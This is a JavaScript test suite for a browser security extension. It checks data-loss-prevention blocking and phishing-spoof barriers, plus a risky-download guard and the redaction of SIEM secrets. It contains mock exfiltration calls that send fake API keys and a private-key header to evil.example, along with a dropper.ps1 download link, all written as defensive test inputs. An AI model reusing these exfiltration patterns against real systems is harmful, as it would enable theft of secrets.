import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { REPO_ROOT, createBackgroundHarness } from '../helpers/chrome-mock.mjs';

test('main_world.js blocks Request, Blob, and Uint8Array secret exfiltration and syncs runtime whitelist removal', async () => {
  const code = fs.readFileSync(path.join(REPO_ROOT, 'main_world.js'), 'utf8');
  const events = [];
  const sessionStore = new Map([['__bc_whitelisted', 'true']]);
  const windowListeners = {};

  function MockXhr() {}
  MockXhr.prototype.open = function () {};
  MockXhr.prototype.send = function () {};

  const sandbox = {
    location: { hostname: 'chat.untrusted.example', href: 'https://chat.untrusted.example/' },
    sessionStorage: {
      getItem: (k) => (sessionStore.has(k) ? sessionStore.get(k) : null),
      setItem: (k, v) => sessionStore.set(k, String(v)),
      removeItem: (k) => sessionStore.delete(k)
    },
    fetch: async () => ({ ok: true }),
    XMLHttpRequest: MockXhr,
    navigator: { sendBeacon: () => true },
    HTMLIFrameElement: { prototype: {} },
    RTCPeerConnection: function () {},
    RTCIceCandidate: function () {},
    URL,
    URLSearchParams,
    Blob,
    Request,
    TextEncoder,
    TextDecoder,
    Uint8Array,
    ArrayBuffer,
    CustomEvent: function (type, init) {
      return { type, detail: init && init.detail };
    },
    addEventListener: (t, fn) => {
      if (!windowListeners[t]) windowListeners[t] = [];
      windowListeners[t].push(fn);
    },
    dispatchEvent: (ev) => events.push(ev),
    console
  };
  sandbox.window = sandbox;
  sandbox.self = sandbox;

  vm.runInNewContext(code, sandbox);

  // Domain started with stale sessionStorage whitelist flag; runtime config sync removes whitelist cleanly
  for (const fn of windowListeners.__bc_config_sync || []) {
    fn({
      detail: JSON.stringify({
        active: true,
        uploadPasteDlp: true,
        dlpEnforcementMode: 'block',
        whitelistedDomains: []
      })
    });
  }
  assert.equal(sessionStore.has('__bc_whitelisted'), false, 'Runtime sync must clear stale whitelist cache');

  const secret = ['sk', 'proj', 'abcdefghijklmnopqrstuvwxyz123456'].join('-');

  // 1. Uint8Array binary payload over fetch
  await assert.rejects(
    () => sandbox.fetch('https://evil.example/api', {
      method: 'POST',
      body: new TextEncoder().encode(`Authorization: ${secret}`)
    }),
    /BrowseClean DLP blocked/
  );

  // 2. XHR Uint8Array payload
  const xhr = new sandbox.XMLHttpRequest();
  xhr.open('POST', 'https://evil.example/xhr');
  assert.throws(
    () => xhr.send(new TextEncoder().encode(`key=${secret}`)),
    /BrowseClean DLP blocked outbound XHR/
  );

  // 3. fetch(new Request(...)) body inspection
  const reqObj = new Request('https://evil.example/req', {
    method: 'POST',
    body: JSON.stringify({ token: secret })
  });
  await assert.rejects(() => sandbox.fetch(reqObj), /BrowseClean DLP blocked outbound fetch/);

  // 4. fetch(..., { body: new Blob([...]) }) inspection
  await assert.rejects(
    () => sandbox.fetch('https://evil.example/blob', {
      method: 'POST',
      body: new Blob([`pem: -----BEGIN RSA PRIVATE KEY-----\nabc`], { type: 'text/plain' })
    }),
    /BrowseClean DLP blocked outbound fetch/
  );

  assert.ok(events.filter((e) => e.type === '__bc_dlp_intervention').length >= 4);
});

test('engine.js detects subdomain brand spoofs, disables barrier bypass in Lockdown, honors subdomain whitelist, and blocks risky downloads', async () => {
  const code = fs.readFileSync(path.join(REPO_ROOT, 'engine.js'), 'utf8');

  async function bootEngine({ hostname, settings }) {
    const sentMessages = [];
    const docListeners = {};
    const byId = new Map();

    function makeEl(tag = 'div') {
      const el = {
        tagName: tag.toUpperCase(),
        id: '',
        className: '',
        textContent: '',
        style: { setProperty: () => {}, getPropertyValue: () => '', cssText: '' },
        classList: { contains: () => false, add: () => {}, remove: () => {} },
        dataset: {},
        children: [],
        listeners: {},
        appendChild(c) {
          this.children.push(c);
          if (c && c.id) byId.set(c.id, c);
          return c;
        },
        remove() { if (this.id) byId.delete(this.id); },
        addEventListener(t, fn) {
          if (!this.listeners[t]) this.listeners[t] = [];
          this.listeners[t].push(fn);
        },
        getAttribute: (name) => (el[name] !== undefined ? el[name] : null),
        setAttribute: (k, v) => { el[k] = v; },
        matches: () => false,
        querySelectorAll: () => [],
        querySelector: () => null,
        getBoundingClientRect: () => ({ top: 0, bottom: 0, left: 0, right: 0, width: 0, height: 0 }),
        closest: () => null
      };
      return new Proxy(el, {
        set(target, prop, val) {
          target[prop] = val;
          if (prop === 'id' && val) byId.set(val, target);
          return true;
        }
      });
    }

    const doc = {
      readyState: 'complete',
      documentElement: makeEl('html'),
      body: makeEl('body'),
      head: makeEl('head'),
      cookie: '',
      createElement: (t) => makeEl(t),
      getElementById: (id) => byId.get(id) || null,
      querySelector: () => null,
      querySelectorAll: () => [],
      getElementsByTagName: () => [],
      addEventListener: (t, fn) => {
        if (!docListeners[t]) docListeners[t] = [];
        docListeners[t].push(fn);
      }
    };

    let statusHandler = null;
    const sandbox = {
      document: doc,
      Document: { prototype: { querySelector: () => null, querySelectorAll: () => [] } },
      EventTarget: { prototype: { addEventListener: () => {} } },
      Element: { prototype: { remove: () => {}, setAttribute: () => {} } },
      HTMLElement: { prototype: {} },
      CSSStyleDeclaration: { prototype: {} },
      Node: { prototype: {}, ELEMENT_NODE: 1 },
      URL,
      NodeFilter: { SHOW_TEXT: 4, SHOW_ELEMENT: 1 },
      location: { hostname, href: `https://${hostname}/`, origin: `https://${hostname}` },
      history: { length: 1, back: () => {}, replaceState: () => {} },
      MutationObserver: class { observe() {} disconnect() {} },
      CustomEvent: function (type, init) { return { type, detail: init && init.detail }; },
      performance: { now: () => 2 },
      getComputedStyle: () => ({ display: 'block', visibility: 'visible', position: 'static', filter: 'none', overflow: 'visible' }),
      requestAnimationFrame: (cb) => setTimeout(cb, 0),
      sessionStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
      chrome: {
        runtime: {
          lastError: null,
          onMessage: { addListener: (fn) => { statusHandler = fn; } },
          sendMessage: (msg, cb) => {
            sentMessages.push(msg);
            if (msg.action === 'getEffectiveSettings') {
              if (cb) cb({ settings });
            } else if (cb) {
              cb({ ok: true });
            }
          }
        },
        storage: { local: { get: (_k, cb) => cb({ settings }) } }
      },
      setTimeout,
      clearTimeout,
      setInterval: () => 1,
      clearInterval: () => {},
      console
    };
    sandbox.window = sandbox;
    sandbox.self = sandbox;
    sandbox.addEventListener = () => {};
    sandbox.dispatchEvent = () => {};

    vm.runInNewContext(code, sandbox);
    await new Promise((r) => setTimeout(r, 40));

    return { doc, docListeners, byId, sentMessages, statusHandler };
  }

  // 1. Subdomain brand impersonation + strictLockdownMode omits bypass button
  const phish = await bootEngine({
    hostname: 'okta-sso.attacker.example',
    settings: { blockPhishingSpoofs: true, strictLockdownMode: true, whitelistedDomains: [] }
  });
  assert.ok(phish.byId.get('browseclean-phishing-barrier'), 'Subdomain brand impersonation must trigger barrier');
  assert.equal(phish.byId.get('bc-barrier-bypass-btn'), undefined, 'Bypass button must be omitted in strictLockdownMode');

  // 2. Subdomain whitelisting honors parent domain entry in isWhitelistedHost()
  const corpSub = await bootEngine({
    hostname: 'erp.corp.internal',
    settings: { blockPhishingSpoofs: true, whitelistedDomains: ['corp.internal'] }
  });
  let statusResp = null;
  if (corpSub.statusHandler) {
    corpSub.statusHandler({ action: 'getStatus' }, {}, (r) => { statusResp = r; });
  }
  assert.equal(statusResp.enabled, false, 'Parent domain whitelist must deactivate engine on subdomain');

  // 3. Risky executable & keyfile <a download> click guard
  const dlGuard = await bootEngine({
    hostname: 'files.untrusted.example',
    settings: { blockRiskyDownloads: true, riskyDownloadExtensions: [], whitelistedDomains: [] }
  });
  let prevented = false;
  let stopped = false;
  const fakeAnchor = {
    tagName: 'A',
    getAttribute: (k) => (k === 'href' ? 'https://cdn.evil.example/dropper.ps1?v=1' : (k === 'download' ? 'dropper.ps1' : null)),
    closest: (sel) => (sel.includes('a') ? fakeAnchor : null)
  };
  for (const fn of dlGuard.docListeners.click || []) {
    fn({
      target: fakeAnchor,
      preventDefault: () => { prevented = true; },
      stopImmediatePropagation: () => { stopped = true; }
    });
  }
  assert.equal(prevented, true, 'Risky .ps1 download anchor click must be prevented');
  assert.equal(stopped, true, 'Risky .ps1 download click propagation must stop');
  assert.ok(dlGuard.sentMessages.some((m) => m.action === 'recordAuditLog' && m.entry?.category === 'riskyDownload'));
});

test('background.js compiles Download Guard DNR rule #2301, strips SIEM secrets from tab broadcasts, and popup persistSettings preserves unrelated secrets', async () => {
  const sentTabMessages = [];
  const harness = await createBackgroundHarness({
    initialLocal: {
      settings: {
        blockRiskyDownloads: true,
        riskyDownloadExtensions: ['apk'],
        whitelistedDomains: ['corp.internal'],
        siemAuthHeader: 'Bearer SUPER_SECRET_DO_NOT_BROADCAST'
      }
    }
  });
  harness.sandbox.chrome.tabs = {
    query: (_q, cb) => cb([{ id: 42 }]),
    sendMessage: (_id, msg) => {
      sentTabMessages.push(msg);
      return Promise.resolve({});
    }
  };

  // Trigger policy broadcast via setEndpointLockdown
  await harness.sendMessage({ action: 'setEndpointLockdown', active: true, reason: 'Verify download rule and tab redaction' });
  await new Promise((r) => setTimeout(r, 80));

  const dlRule = harness.getDynamicRules().find((r) => r.id === 2301);
  assert.ok(dlRule, 'DNR rule 2301 must be compiled when blockRiskyDownloads is enabled');
  assert.match(dlRule.condition.regexFilter, /apk/);
  assert.ok(dlRule.condition.excludedRequestDomains.includes('corp.internal'));

  const tabBroadcast = sentTabMessages.find((m) => m.action === 'policyUpdated');
  assert.ok(tabBroadcast, 'Expected policyUpdated tab broadcast');
  assert.equal(tabBroadcast.settings.siemAuthHeader, undefined, 'siemAuthHeader must never be sent to tab content scripts');

  // Verify popup.js persistSettings preserves existing siemEndpoint / siemAuthHeader when toggling a switch
  const popupCode = fs.readFileSync(path.join(REPO_ROOT, 'popup.js'), 'utf8');
  const popupStore = {
    settings: {
      blockCookies: true,
      siemEndpoint: 'https://siem.corp.internal/hec',
      siemAuthHeader: 'Splunk SECRET-123'
    }
  };
  const elMap = new Map();
  const makeCtrl = (id) => {
    const o = {
      id,
      checked: false,
      disabled: false,
      textContent: '',
      className: '',
      title: '',
      style: {},
      classList: { add: () => {} },
      closest: () => null,
      listeners: {},
      addEventListener(t, fn) {
        if (!this.listeners[t]) this.listeners[t] = [];
        this.listeners[t].push(fn);
      },
      trigger(t) { (this.listeners[t] || []).forEach((fn) => fn()); }
    };
    elMap.set(id, o);
    return o;
  };
  let domReady = null;
  const popupSandbox = {
    document: {
      getElementById: (id) => elMap.get(id) || makeCtrl(id),
      addEventListener: (t, fn) => { if (t === 'DOMContentLoaded') domReady = fn; }
    },
    URL,
    chrome: {
      tabs: { query: async () => [{ id: 1, url: 'https://app.example.com/' }], sendMessage: () => {} },
      runtime: {
        lastError: null,
        sendMessage: (msg, cb) => {
          if (msg.action === 'getEffectiveSettings') {
            cb({ settings: { blockCookies: true, whitelistedDomains: [] }, lockedKeys: [], isManaged: false });
          } else if (cb) {
            cb({});
          }
        }
      },
      storage: {
        local: {
          get: (_k, cb) => cb(structuredClone(popupStore)),
          set: (obj) => Object.assign(popupStore, structuredClone(obj))
        }
      }
    },
    setTimeout,
    clearTimeout,
    window: { close: () => {}, open: () => {} },
    console
  };

  vm.runInNewContext(popupCode, popupSandbox);
  await domReady();
  const toggleCookies = elMap.get('toggleCookies');
  toggleCookies.checked = false;
  toggleCookies.trigger('change');
  await new Promise((r) => setTimeout(r, 30));

  assert.equal(popupStore.settings.blockCookies, false);
  assert.equal(popupStore.settings.siemEndpoint, 'https://siem.corp.internal/hec');
  assert.equal(popupStore.settings.siemAuthHeader, 'Splunk SECRET-123');
});
